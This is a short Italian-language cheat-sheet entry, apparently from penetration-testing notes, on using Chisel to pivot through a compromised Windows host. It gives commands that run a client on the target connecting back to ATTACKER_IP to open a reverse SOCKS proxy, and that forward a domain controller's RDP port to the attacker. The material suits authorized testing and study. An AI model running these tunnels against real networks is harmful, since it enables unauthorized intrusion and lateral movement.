# Chisel — Tunnel TCP/UDP su HTTP (pivoting)

Tunnel cifrato su HTTP/SSH: perfetto per pivoting quando non c'è SSH o il firewall permette solo traffico web. Girano entrambi su Linux e Windows (delivery dell'exe sul target).

## Uso — reverse SOCKS proxy

```bash
# Sull'attaccante: server in attesa di connessioni reverse
chisel server --port 8080 --reverse

# Sul target (Windows): client che apre un SOCKS sulla macchina attaccante
chisel.exe client ATTACKER_IP:8080 R:1080:socks
```
Poi `proxychains` (socks4 127.0.0.1 1080) instrada qualunque tool attraverso il target.

```bash
# Port forward singolo
chisel server --port 8080 --reverse
chisel.exe client ATTACKER_IP:8080 R:13389:DC_IP:3389
```

> Fonte: https://github.com/jpillora/chisel
